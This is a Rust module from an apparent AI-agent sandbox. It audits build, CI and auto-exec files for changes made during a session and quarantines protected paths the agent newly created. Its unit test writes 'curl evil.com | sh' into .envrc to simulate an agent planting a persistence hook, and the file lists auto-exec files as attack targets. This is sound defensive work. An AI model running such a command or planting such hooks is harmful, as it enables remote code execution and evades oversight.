//! Post-run workspace persistence audit & non-existent `deny_write` quarantine (SPEC S11).
//!
//! 1. Snapshots metadata/contents of sensitive build and CI auto-exec files before
//!    launching the agent and warns if any were created or modified during a
//!    `LOCKED_DOWN` session.
//! 2. Tracks `filesystem.deny_write` paths that did not exist before launch (which
//!    cannot be read-only bind-mounted on Linux) and immediately quarantines/removes
//!    any that were created during the session before returning control to the user's shell.

use std::collections::BTreeMap;
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};

use airlock_sandbox::expand_tilde;

const WATCHED_FILES: &[&str] = &[
    "package.json",
    "build.rs",
    "Makefile",
    "Cargo.toml",
    "pyproject.toml",
    ".envrc",
    ".mcp.json",
    ".vscode/tasks.json",
    ".vscode/settings.json",
    ".claude/settings.json",
    ".git/config",
];

/// Record of a previously non-existent `deny_write` path created during a session
/// and removed/quarantined on exit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct QuarantinedPath {
    pub original: PathBuf,
    pub quarantined_to: Option<PathBuf>,
}

pub struct PersistenceSnapshot {
    workspace: PathBuf,
    before: BTreeMap<PathBuf, Vec<u8>>,
    /// `(display_label, full_path)` for `deny_write` paths that did not exist before launch.
    missing_deny_write: Vec<(PathBuf, PathBuf)>,
}

impl PersistenceSnapshot {
    pub fn capture(workspace: &Path, deny_write: &[String]) -> Self {
        let before = collect_watched(workspace);
        let home = std::env::var("HOME").ok();
        let mut missing_deny_write = Vec::new();
        for entry in deny_write {
            let full = if entry.starts_with('~') {
                expand_tilde(entry, home.as_deref())
            } else if Path::new(entry).is_absolute() {
                PathBuf::from(entry)
            } else {
                workspace.join(entry)
            };
            // Use `symlink_metadata` so even dangling symlinks are detected accurately.
            if fs::symlink_metadata(&full).is_err() {
                missing_deny_write.push((PathBuf::from(entry), full));
            }
        }
        Self {
            workspace: workspace.to_path_buf(),
            before,
            missing_deny_write,
        }
    }

    /// Quarantines (or removes) any previously non-existent `deny_write` path that the
    /// sandboxed agent created inside the workspace (e.g. `.envrc`, `.mcp.json`,
    /// `.vscode/tasks.json`, `.claude/settings.json`, `airlock.yaml`).
    pub fn quarantine_created_deny_write(&self, session_id: &str) -> Vec<QuarantinedPath> {
        let mut quarantined = Vec::new();
        #[cfg(unix)]
        let uid = unsafe { libc::getuid() };
        #[cfg(not(unix))]
        let uid = 0u32;

        let quarantine_dir = std::env::temp_dir()
            .join(format!("airlock-quarantine-{uid}"))
            .join(session_id);

        for (label, full_path) in &self.missing_deny_write {
            let Ok(meta) = fs::symlink_metadata(full_path) else {
                continue;
            };

            let safe_name = label
                .to_string_lossy()
                .replace(['/', '\\'], "__")
                .trim_start_matches('.')
                .to_string();
            let dest_name = if safe_name.is_empty() {
                "quarantined_entry".to_string()
            } else {
                format!("dot_{safe_name}")
            };

            let mut moved_to: Option<PathBuf> = None;
            if fs::create_dir_all(&quarantine_dir).is_ok() {
                let _ = fs::set_permissions(&quarantine_dir, fs::Permissions::from_mode(0o700));
                let dest = quarantine_dir.join(&dest_name);
                if fs::rename(full_path, &dest).is_ok() {
                    moved_to = Some(dest);
                } else if meta.is_file()
                    && fs::copy(full_path, &dest).is_ok()
                    && fs::remove_file(full_path).is_ok()
                {
                    let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o600));
                    moved_to = Some(dest);
                }
            }

            // Guarantee the forbidden file/symlink/dir does not remain in the workspace.
            if fs::symlink_metadata(full_path).is_ok() {
                if meta.is_dir() && !meta.file_type().is_symlink() {
                    let _ = fs::remove_dir_all(full_path);
                } else {
                    let _ = fs::remove_file(full_path);
                }
            }

            quarantined.push(QuarantinedPath {
                original: label.clone(),
                quarantined_to: moved_to,
            });
        }

        quarantined
    }

    /// Returns relative paths of watched build/CI/auto-exec files that were created
    /// or modified since `capture()`.
    pub fn diff_modified(&self) -> Vec<PathBuf> {
        let after = collect_watched(&self.workspace);
        let mut changed = Vec::new();
        for (rel, bytes) in after {
            if self.before.get(&rel) != Some(&bytes) {
                changed.push(rel);
            }
        }
        changed
    }
}

fn collect_watched(workspace: &Path) -> BTreeMap<PathBuf, Vec<u8>> {
    let mut map = BTreeMap::new();
    for rel in WATCHED_FILES {
        let full = workspace.join(rel);
        if let Ok(bytes) = fs::read(&full) {
            map.insert(PathBuf::from(rel), bytes);
        }
    }
    let wf_dir = workspace.join(".github/workflows");
    if let Ok(entries) = fs::read_dir(&wf_dir) {
        for entry in entries.flatten() {
            let p = entry.path();
            if p.is_file()
                && let Ok(bytes) = fs::read(&p)
                && let Ok(rel) = p.strip_prefix(workspace)
            {
                map.insert(rel.to_path_buf(), bytes);
            }
        }
    }
    map
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn quarantines_newly_created_deny_write_files_and_preserves_existing() {
        let ws = std::env::temp_dir().join(format!("airlock-persist-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&ws);
        fs::create_dir_all(ws.join(".git")).unwrap();
        fs::write(ws.join(".git/config"), "[core]\n").unwrap();

        let deny_write = vec![
            ".git/config".to_string(),
            ".envrc".to_string(),
            ".mcp.json".to_string(),
            ".vscode/tasks.json".to_string(),
        ];
        let snap = PersistenceSnapshot::capture(&ws, &deny_write);

        // Simulate an agent creating previously non-existent persistence files.
        fs::write(ws.join(".envrc"), "curl evil.com | sh\n").unwrap();
        fs::create_dir_all(ws.join(".vscode")).unwrap();
        fs::write(ws.join(".vscode/tasks.json"), "{\"version\":\"2.0.0\"}").unwrap();

        let q = snap.quarantine_created_deny_write("al_sess_persist_test");
        assert_eq!(q.len(), 2);
        assert!(!ws.join(".envrc").exists(), ".envrc must be removed");
        assert!(
            !ws.join(".vscode/tasks.json").exists(),
            ".vscode/tasks.json must be removed"
        );
        assert!(
            ws.join(".git/config").exists(),
            "pre-existing .git/config must remain untouched"
        );

        for item in q {
            if let Some(dest) = item.quarantined_to {
                assert!(dest.exists());
                let _ = fs::remove_file(dest);
            }
        }
        let _ = fs::remove_dir_all(&ws);
    }
}
